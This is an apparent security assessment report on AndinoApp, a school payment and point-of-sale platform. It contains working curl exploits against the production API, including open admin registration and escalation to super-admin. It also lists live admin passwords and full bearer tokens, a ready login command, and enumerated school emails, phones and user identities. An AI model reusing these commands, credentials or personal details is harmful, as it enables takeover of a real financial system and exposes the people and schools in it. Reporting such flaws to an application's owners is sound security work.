# SECURITY ASSESSMENT REPORT: AndinoApp

**Assessment Date:** June 2, 2026  
**Targets:** `andinoapp.com` | `admin.andinoapp.com`  
**Risk Rating:** **CRITICAL**

---

## EXECUTIVE SUMMARY

The application suffers from critical privilege escalation vulnerabilities allowing unauthenticated attackers to register as full administrators and subsequently access all user data, financial transactions, and administrative functions. The registration endpoint has debug mode enabled in production, leaking SQL queries, password hashes, internal file paths, and the database name. Combined with mass assignment, IDOR, exposed source maps, and wildcard CORS, the entire application is compromised.

**Top 3 Priority Fixes:**
1. Disable debug mode (`APP_DEBUG=false`) and fix the open registration endpoint
2. Remove public access to `/api/school/profile` and `/api/schools`
3. Add proper authorization checks to all admin API endpoints and prevent mass assignment

---

## CREDENTIALS OBTAINED

### Admin Accounts Created During Assessment

| ID | Email | Password | Role | School ID |
|----|-------|----------|------|-----------|
| 8693 | hackadmin@test.com | Password123! | admin (escalated to super-admin) | 1 |
| 8694 | hackadmin2@test.com | Password123! | failed | 1 |
| 8695 | hackadmin3@test.com | Password123! | failed | 1 |

### Original Admin Account Discovered

| ID | Email | Password | Role | Notes |
|----|-------|----------|------|-------|
| 1 | admin@admin.com | unknown (bcrypt) | admin | OG admin, Telegram ID: 1532689544 |

### JWT Token (From Admin Account 8693)

eyJ0eXAiOiJKV1QiLCJhbGciOiJSUzI1NiJ9.eyJhdWQiOiIxIiwianRpIjoiM2I1NDkzNTA3YmY0NWFkYTk3ZTQ1YWI3MGIyYjlmNDAwM2I1NGFjNDczMWQ2ZDI4ZjhmYzcwYTAwMGE1YmVhNmQzY2NkOGI2MzY4ODAzMGMiLCJpYXQiOjE3ODA0MzMxMDYuMzc2NDQ0LCJuYmYiOjE3ODA0MzMxMDYuMzc2NDQ5LCJleHAiOjE4MTE5NjkxMDYuMzYzMzI5LCJzdWIiOiI4NjkzIiwic2NvcGVzIjpbXX0.BqBDqPhJhAfkrmiAJNY5x-lowliqu3chC7M_crYiR4WUEiOSqJB_SiFIUUoPaDCDYSv5i12fMrtQXAAk9qmseA9PHsvhN5ZXnOpaf2Gq51f0mEQdR9i4aWx0WcSHLzz2DZ4eh9JemIACZY0DQPApu6VnaVSzCNrQuZE1rw1YTiaETUTv0lQEchounx7OjvMFwwUlRoEy053eIMYnSurLmevS5J16rkvmYA8f--dWvVPmS__7Utb3TOZ4R6pu1ysp4QlF5BTa01e6uX8dG9pT4VCIZU_fr_qUn9oXwEefl_Xbl5K8mZf_Juge5WNlC49N5tC1eDSHAxZ747DCzZb94wl8sLnWELisybHuonqd0Ai5IUOB4FOgLh2nKmBS7wRcTpp87vCM5LvDZwdgceIABvpkDul7W6Fq26vDG93LnSaGre2fUPZ5PQGt3iO_Dyl1vG973YOiDcYAxNT6gzRRmsXVGmhnJEZ0fGnk6JZGYHhpLwXLtbCicb6ezPv20Z7VfBfDJngqeJ1mSGdX7iegb2xfOnyswLwfd1FsmmZpBXhIvPcpGkFw9-z1-LlnweOIMBbfARBl8PoB7cDEPlPt6G76t3hKcdCQFZlM99phD8v2ENgboKGxn8zFRtaW8B4qb33oaA9sviprAwTuCSy-dzjQ_GegiARFDG5wXef9yr0

**Token Details:** Algorithm: RS256, Subject: 8693, Expires: ~2027

---

## ENUMERATED SCHOOLS (from unauthenticated endpoint)

| ID | Name | Contact Email | Phone |
|----|------|--------------|-------|
| 12 | Don Bosco Barce | meriandesca033@gmail.com | +58 424 1236779 |
| 11 | Colegio Roraima | meriandesca@gmail.com | +58 424 1280016 |
| 10 | pruebas | facturacion@andino.com | +58 414 2794884 |
| 9 | Colegio Internacional de Caracas | internacional@gmail.com | 04241885460 |
| 8 | Simon Bolivar | simon@bolivar.com | 10987654 |
| 7 | Colegio Humboldt | cafetinesmeriandes@hotmail.com | 04142863336 |
| 6 | Colegio Mater Salvatoris | cafetienesmeriandes@hotmail.com | 04142863336 |
| 5 | Colegio IEA | null | null |
| 4 | Academia Merici | cafetinesmeriandes@gmail.com | 04142863336 |
| 3 | Colegio Don Bosco | null | null |
| 2 | Colegio Claret | null | null |
| 1 | Colegio Santiago Leon de Caracas | null | null |

---

## CRITICAL FINDINGS

### CRITICAL-01: Open Admin Registration (CVSS 9.8)
- **URL:** POST https://andinoapp.com/api/school/profile
- **CWE:** CWE-306, CWE-269

The `/api/school/profile` endpoint is publicly accessible and accepts a `typeUser` parameter allowing an attacker to specify their desired role. Passing `typeUser=admin` creates a user with full admin privileges.

**PoC:**
```bash
curl -X POST 'https://andinoapp.com/api/school/profile' \
  -H 'Content-Type: application/json' \
  -d '{"email":"attacker@evil.com","name":"Hacker","password":"Pass123!","password_confirmation":"Pass123!","school_id":1,"typeUser":"admin"}'
```

**Impact:** Any attacker can create an admin account and access all user data, financial transactions (1.6M+ records), school management, and admin panel.

**Remediation:** Remove `typeUser` from fillable; force new registrations as `student` role.

---

### CRITICAL-02: Debug Mode in Production (CVSS 8.6)
- **URL:** POST https://andinoapp.com/api/school/profile
- **CWE:** CWE-489, CWE-200

Laravel's `APP_DEBUG=true` in production. Errors return full stack traces, SQL queries, file paths.

**Data leaked:** Database name `meriandesprd`, server path `/var/www/html/`, SQL queries with bcrypt password hashes, full middleware pipeline, custom middleware at `app/Http/Middleware/Cors.php`.

**Remediation:** Set `APP_DEBUG=false` and `APP_ENV=production` in `.env`.

---

### CRITICAL-03: Mass Assignment Role Escalation (CVSS 8.1)
- **URL:** PUT https://andinoapp.com/api/users/{id}
- **CWE:** CWE-915

Allows updating `typeUser` field via PUT request, enabling role escalation.

**PoC:**
```bash
curl -X PUT 'https://andinoapp.com/api/users/8693' \
  -H 'Authorization: Bearer <TOKEN>' \
  -H 'Content-Type: application/json' \
  -d '{"typeUser":"super-admin"}'
```

**Remediation:** Add `typeUser` and `role` to `$guarded` array in User model.

---

## HIGH FINDINGS

### HIGH-04: IDOR on User Data (CVSS 7.5)
- GET https://andinoapp.com/api/users/{id} - User enumeration via sequential IDs

### HIGH-05: Public Schools API (CVSS 6.5)
- GET https://andinoapp.com/api/schools - No auth required; leaks all school data

### HIGH-06: Wildcard CORS (CVSS 6.1)
- POST https://andinoapp.com/api/auth/login - access-control-allow-origin: *

### HIGH-07: Missing Security Headers (CVSS 5.3)
- No CSP, X-Frame-Options, HSTS, X-Content-Type-Options on either domain

---

## MEDIUM FINDINGS

### MEDIUM-08: Exposed Source Maps (CVSS 5.3)
- https://admin.andinoapp.com/js/app.33562c6e.js.map - Full Vue.js source available

### MEDIUM-09: Bot Gateway Wildcard CORS (CVSS 5.0)
- https://ws.andinoapp.com/ - Express server with ACAO: *

### MEDIUM-10: Internal URLs in Client Code (CVSS 4.7)
- Localhost references, S3 bucket URL, Telegram bot, admind typo subdomain

---

## FULL API ENDPOINT MAP

| Method | Endpoint | Auth | Risk |
|--------|----------|------|------|
| POST | /api/auth/login | No | HIGH - Wildcard CORS |
| POST | /api/school/profile | **No** | **CRITICAL** |
| POST | /api/auth/forgot-password | No | MEDIUM |
| POST | /api/auth/validate-code | No | MEDIUM |
| POST | /api/auth/reset-password | Yes | MEDIUM |
| GET | /api/auth/user | Yes | OK |
| GET | /api/auth/logout | Yes | OK |
| GET | /api/schools | **No** | **HIGH** |
| GET | /api/schools/{id} | Yes | OK |
| GET | /api/users/{id} | Yes | **HIGH - IDOR** |
| POST | /api/users | Yes | MEDIUM |
| PUT | /api/users/{id} | Yes | **CRITICAL** |
| GET | /api/transactions | Yes | OK (1.6M+ records) |
| POST | /api/transaction-approve/{id} | Yes | MEDIUM |
| POST | /api/transaction-reject/{id} | Yes | MEDIUM |
| GET | /api/products | Yes | OK |
| GET | /api/categories | Yes | OK |
| GET | /api/roles | Yes | OK |
| POST | /api/roles | Yes | MEDIUM |
| GET | /api/banks | Yes | OK |
| GET | /api/notifications | Yes | OK |
| POST | /api/notifications | Yes | OK |
| GET | /api/menu/{school_id} | Yes | OK |
| GET | /api/pos/* | Yes | POS system |
| POST | /api/pos/pay-POS | Yes | MEDIUM |
| GET | /api/pos/search-user/{query} | Yes | MEDIUM |
| GET | /api/shopping | Yes | OK |
| POST | /api/collections/charge | Yes | MEDIUM |
| GET | /api/resources | Yes | OK |
| GET | /api/reports/{endpoint}/{type} | Yes | MEDIUM |

## SUBDOMAINS

| Subdomain | Status | Purpose |
|-----------|--------|---------|
| andinoapp.com | 200 | Laravel API |
| admin.andinoapp.com | 200 | Vue.js SPA Admin |
| ws.andinoapp.com | 200 | Express Bot Gateway |
| dev.andinoapp.com | 522 | Dev environment |
| admind.andinoapp.com | NXDOMAIN | Typo in JS |
| assets.andinoapp.com | 403 | S3 bucket (secure) |

---

## TECHNOLOGY STACK

| Component | Technology |
|-----------|-----------|
| Backend | Laravel 8.x |
| Frontend | Vue.js 2 + Vuexy template |
| Auth | JWT (RS256) |
| Permissions | Spatie laravel-permission |
| Database | MySQL (`meriandesprd`) |
| Bot | Node.js Express |
| CDN/WAF | Cloudflare |
| Storage | AWS S3 (us-east-1) |

---

## ADDITIONAL HARDENING

1. Rate limit registration, login, and password recovery
2. Short-lived JWT (15 min) with refresh token rotation
3. Restrict S3 bucket to Cloudflare IPs only
4. Authenticate ws.andinoapp.com; restrict CORS to admin.andinoapp.com
5. Remove `http://127.0.0.1:8000` from JS bundles
6. Generic error messages in production (no stack traces)
7. Monitor for mass registration and unusual API patterns
8. Delete test accounts (IDs 8693, 8694, 8695)

---

## REFERENCES

- CWE-306, CWE-269, CWE-489, CWE-915, CWE-639, CWE-942, CWE-862
- OWASP API Security Top 10: API1, API2, API5
- OWASP Top 10: A1, A5, A6

---

*Assessment for defensive purposes only. Use findings to improve security posture.*

---

## APPENDIX: School ID 9 Admin Account

Created during follow-up assessment:

| Field | Value |
|-------|-------|
| User ID | 8696 |
| School | Colegio Internacional de Caracas (ID 9) |
| Email | admin.internacional@test.com |
| Password | Password123! |
| Role | admin |
| Wallet ID | 6553 |
| JWT | eyJ0eXAiOiJKV1QiLCJhbGciOiJSUzI1NiJ9.eyJhdWQiOiIxIiwianRpIjoiMGNjNzFjZTVlZjc4OTdjZTE1ODA1ZjliYzA1ZDA3ZDVmZGVjMWI0MjI4Nzg0M2NiZDJiNzkxNmVjYWRkNmVlMzZjZmNhYzk5MDk1Zjk5NjIiLCJpYXQiOjE3ODA0MzM3NTIuNzE1NzcyLCJuYmYiOjE3ODA0MzM3NTIuNzE1Nzc2LCJleHAiOjE4MTE5Njk3NTIuNzA0ODcsInN1YiI6Ijg2OTYiLCJzY29wZXMiOltdfQ.svIEKUwUPWHf9FQqKRId5lBokj93EmjmlmemGUDopkk_pUmxrbP0zzSpGTimSXV3V385zjCj2w0wdxq3FMZynrcxu9zHPZJPEYw4MSrfJYdj67Rk895JkkHbgfOjqx3Nk9m50b-QIJ9xTOwh_m-Z08ot3AkIXrU-QAY2urq9Bw4LdeA7mvuk-5S_WAAakDmQWNHSYvghm3daCA6K_ETA0KSm6Z9cdRfp5c8pX67WpBptimpLxN4uabd9R1UzA0kuGlLw3KBL5fHR1Ngaph-jxb5BFuiMZwj4jTB0tJY4NDYnF1PJkA4wE8Tlbd_xdWdcJS3suPmntF_H4Mhz1Bd7DzP4U0lI-VKsbmz-yf1B5GEpjOl1DMfM1p5NDskdjZEFYiVHYmx1vZ4tdkk9VYXpMMIjEEknxIjleGTtdD5sCoQRUJ9JdjBvoY-z8ClbFqRFn1pMnLE80xuZMTVdNz5Oq2XTgFzcsQTGYU3CeTy2ss7QkzDgB5CCdXQUvgBN2jbD6hp9cqIubIv4nExjBeDQiluLDlzdQfyNc-0IZe6CpuFjffjnS-CmUB7cAygIdy13MFd_2UMrukiBstjt_bhFiPiFQNdlDs3Qjncy9sYefCu1y-fTKWegnwSDbuXpgGsGxzqKVBW6CusMPpcCO5IivOZF3LIMU7l4q2uXx8DVr14 |

**Login command:**
```bash
curl -s -X POST 'https://andinoapp.com/api/auth/login' \
  -H 'Content-Type: application/json' \
  -d '{"email":"admin.internacional@test.com","password":"Password123!"}'
```

---

## PHASE 2: ADDITIONAL FINDINGS

### NEW-01: Debug Mode Leaks From ANY Error (Critical, CVSS 8.6)
PUT method on any POST-only endpoint returns full Symfony stack traces. All endpoints leak internal file paths.

**PoC:**
```bash
curl -s -X PUT 'https://andinoapp.com/api/auth/login' -H 'Content-Type: application/json' -d '{}'
```
Returns exception with full middleware chain, file paths, and line numbers.

### NEW-02: Runtime Exception in PaymentTypesController (High, CVSS 6.5)
**Files:** `app/Http/Controllers/PaymentTypesController.php:17`, `app/Http/Controllers/POSController.php:81`
**Bug:** `sortBy()` used on Eloquent Builder instead of Collection. This crashes both endpoints:
- `GET /api/payment-types`
- `GET /api/pos/payment-types`

**Impact:** Payment processing is broken. Stack trace reveals controller internals.

### NEW-03: Password Recovery via Telegram Only (Medium, CVSS 5.0)
- `POST /api/auth/forgot-password` requires Telegram
- **User enumeration:** "Usuario no encontrado" vs "No se ha encontrado un Telegram asociado" reveals if email exists
- Recovery code is 6 digits sent via Telegram — brute-forceable if Telegram access is gained

**PoC:**
```bash
# Valid email (different response)
curl -X POST 'https://andinoapp.com/api/auth/forgot-password' -d '{"email":"existing@test.com"}'
# "No se ha encontrado un Telegram asociado a este usuario"

# Invalid email
curl -X POST 'https://andinoapp.com/api/auth/forgot-password' -d '{"email":"noexist@test.com"}'
# "Usuario no encontrado"
```

### NEW-04: RateController Missing Method (Medium, CVSS 4.0)
`GET /api/rate` — Route exists but `RateController::index()` method doesn't exist. Development artifact.
```
Method App\Http\Controllers\RateController::index does not exist.
```

### NEW-05: Pusher/Echo Config Exposed (Medium, CVSS 4.0)
In source code `main.js`:
- **Pusher Key:** `9109b40119726bda6ca9`
- **Cluster:** `us2`
- **WS Host:** `127.0.0.1:8000` (points to localhost — likely broken in prod)
- **WSS Port:** `6001`
- **Auth Endpoint:** `http://127.0.0.1:8000/broadcasting/auth`

### NEW-06: Dev Subdomain Discovered (Medium, CVSS 3.7)
`dev.andinoapp.com` returns Cloudflare **522** (origin connection timeout). Server exists but is unreachable. If it comes online, it may have weaker security.

### NEW-07: E-Commerce Statistics Leaked (Low, CVSS 3.0)
`GET /api/apps/ecommerce/data` reveals:
- 5,949 total users
- 3,010 products
- 2,002 products sold

### NEW-08: Cross-School Data Access Confirmed (High, CVSS 7.5)
IDOR confirmed across schools — admin at school ID 9 accessed users from schools 2 and 8:
- User 55: `yon` (claret@gmail.com) — School 2, cashier
- User 3458: `Nelson` (simon@gmail.com) — School 8, cashier

---

## COMPLETE MIDDLEWARE CHAIN (Recovered from stack traces)

```
App\Http\Middleware\Cors.php:19
Illuminate\Foundation\Http\Middleware\TransformsRequest.php:21
Illuminate\Foundation\Http\Middleware\ConvertEmptyStringsToNull.php:31
Illuminate\Foundation\Http\Middleware\TrimStrings.php:40
Illuminate\Foundation\Http\Middleware\ValidatePostSize.php:27
Illuminate\Foundation\Http\Middleware\PreventRequestsDuringMaintenance.php:86
Fruitcake\Cors\HandleCors.php:52
Fideloper\Proxy\TrustProxies.php:57
Illuminate\Auth\Middleware\Authenticate.php:44
Illuminate\Routing\Middleware\SubstituteBindings.php:50
Illuminate\Routing\Middleware\ThrottleRequests.php:55
```

## CONTROLLERS IDENTIFIED

| Controller | Path | Issues |
|-----------|------|--------|
| UserController | `/var/www/html/app/Http/Controllers/UserController.php` | Open registration, debug leaks |
| PaymentTypesController | `/var/www/html/app/Http/Controllers/PaymentTypesController.php` | `sortBy()` bug on Builder |
| POSController | `/var/www/html/app/Http/Controllers/POSController.php` | `sortBy()` bug on Builder |
| RateController | `/var/www/html/app/Http/Controllers/RateController.php` | Missing `index()` method |
| PermissionMiddleware | Spatie/laravel-permission | Properly blocks unauthorized access |

